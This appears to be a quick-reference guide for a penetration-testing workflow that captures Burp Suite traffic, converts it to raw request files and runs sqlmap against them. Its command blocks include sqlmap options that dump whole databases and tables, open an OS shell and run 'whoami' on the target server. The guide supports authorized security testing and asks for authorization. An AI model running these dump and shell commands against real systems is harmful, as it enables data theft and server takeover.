# Complete Burp to SQLMap Workflow - Quick Reference

## Overview

You now have a complete automation suite for:
1. **Capturing** HTTP requests from Burp Suite
2. **Converting** them to sqlmap-compatible RAW HTTP format
3. **Testing** for SQL injection vulnerabilities

## Available Scripts

### 1. Complete Workflow (Recommended Starting Point)
**File**: `burp-capture-to-sqlmap.ps1`

Combines capture and conversion in one command.

```powershell
# Capture for 5 minutes and convert to sqlmap format
.\burp-capture-to-sqlmap.ps1

# Custom duration (120 seconds)
.\burp-capture-to-sqlmap.ps1 -CaptureDuration 120

# Skip capture, only convert existing file
.\burp-capture-to-sqlmap.ps1 -SkipCapture -InputFile "captured-requests.txt"
```

### 2. Conversion Only
**File**: `burp-to-sqlmap.ps1`

Convert pre-captured Burp files to sqlmap format.

```powershell
.\burp-to-sqlmap.ps1 -InputFile "captured-requests_20260718.txt"
```

### 3. Batch Wrapper (Easiest)
**File**: `burp-to-sqlmap.bat`

Simple batch interface for conversion.

```batch
burp-to-sqlmap.bat captured-requests.txt C:\sqlmap\requests
```

## Step-by-Step Workflow

### Step 1: Capture Requests
```powershell
# Run the complete workflow
.\burp-capture-to-sqlmap.ps1
```

This will:
- Launch Burp Suite (if not running)
- Capture HTTP traffic for 5 minutes
- Save raw capture to Documents folder

**Configure your browser proxy during capture:**
- HTTP Proxy: 127.0.0.1:8080
- HTTPS Proxy: 127.0.0.1:8080
- Or use Burp Browser (built-in)

### Step 2: Convert and Save
After capturing, the script automatically:
- Parses captured requests
- Converts to sqlmap format
- Creates individual .txt files
- Saves to `sqlmap_requests_TIMESTAMP/`

### Step 3: Test with SQLMap

#### Single Request
```bash
sqlmap -r "sqlmap_requests_20260718_145032\request_001_GET_products.txt" --batch
```

#### All Requests (PowerShell)
```powershell
$dir = "sqlmap_requests_20260718_145032"
Get-ChildItem "$dir\*.txt" | ForEach-Object {
    Write-Host "Testing: $($_.Name)"
    sqlmap -r $_.FullName --batch
}
```

#### Common sqlmap Options
```bash
# Enumerate databases
sqlmap -r request.txt --dbs

# List tables in database
sqlmap -r request.txt --tables -D database_name

# Dump table data
sqlmap -r request.txt --dump -D database_name -T table_name

# Get OS shell
sqlmap -r request.txt --os-shell

# Batch mode (answer yes to all)
sqlmap -r request.txt --batch
```

## File Locations

| Item | Location |
|------|----------|
| Capture files | `C:\Users\[USER]\Documents\captured-requests_*.txt` |
| SQLMap requests | `C:\Users\[USER]\Documents\sqlmap_requests_*/` |
| Individual requests | `request_001_GET_*.txt`, `request_002_POST_*.txt`, etc. |

## Output Format Example

Your captured requests are saved in RAW HTTP format:

```
GET /products?id=1 HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Connection: keep-alive

```

For POST:
```
POST /login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/x-www-form-urlencoded
Content-Length: 32
Connection: keep-alive

username=admin&password=test123
```

## Real-World Example

### Full Workflow
```powershell
# Step 1: Start capture
.\burp-capture-to-sqlmap.ps1 -CaptureDuration 600

# Step 2: Browse application (10 minutes)
# - Configure browser proxy to 127.0.0.1:8080
# - Visit target URLs
# - Interact with application

# Step 3: Requests are automatically converted
# Output shows: "Saved to: sqlmap_requests_20260718_145032"

# Step 4: Test requests
cd sqlmap_requests_20260718_145032
sqlmap -r request_001_GET_products.txt --batch --dbs

# Step 5: If vulnerable, enumerate
sqlmap -r request_001_GET_products.txt --batch --dump -D database_name
```

## Troubleshooting

### Issue: No requests captured
**Solution:**
1. Ensure Burp Suite is running
2. Check browser proxy settings point to 127.0.0.1:8080
3. Verify traffic is captured in Burp's HTTP History
4. Re-run capture and browse more pages

### Issue: Conversion fails
**Solution:**
1. Check input file exists and path is correct
2. Verify file is from Burp Suite capture
3. Check output directory is writable

### Issue: SQLMap not found
**Solution:**
```powershell
# Install via pip
pip install sqlmap

# Or download
git clone https://github.com/sqlmapproject/sqlmap.git
```

### Issue: No SQL injection detected
**Try:**
```bash
sqlmap -r request.txt --technique=TIME
sqlmap -r request.txt --technique=UNION
sqlmap -r request.txt --technique=ERROR
sqlmap -r request.txt --os-cmd "whoami"
```

## Security Reminders

⚠️ **Important:**
- Always get authorization before testing
- Captured files may contain sensitive data
- Delete request files after testing
- Don't commit captured requests to version control
- Protect output directories with appropriate permissions

## Quick Command Reference

```powershell
# Capture workflow
.\burp-capture-to-sqlmap.ps1

# Convert only
.\burp-to-sqlmap.ps1 -InputFile "file.txt"

# List generated requests
ls sqlmap_requests_*\*.txt

# Test all requests
cd sqlmap_requests_*
Get-ChildItem *.txt | % { sqlmap -r $_.FullName --batch }
```

## Documentation

For detailed information, see:
- **BURP_CAPTURE_GUIDE.md** - Full Burp capture documentation
- **SQLMAP_INTEGRATION.md** - Complete SQLMap integration guide

## Getting Help

```powershell
# Show script help
.\burp-capture-to-sqlmap.ps1 -?
.\burp-to-sqlmap.ps1 -?

# Verbose output
.\burp-capture-to-sqlmap.ps1 -CaptureDuration 60
```

---

**Created**: 2026-07-18
**Ready to use!**
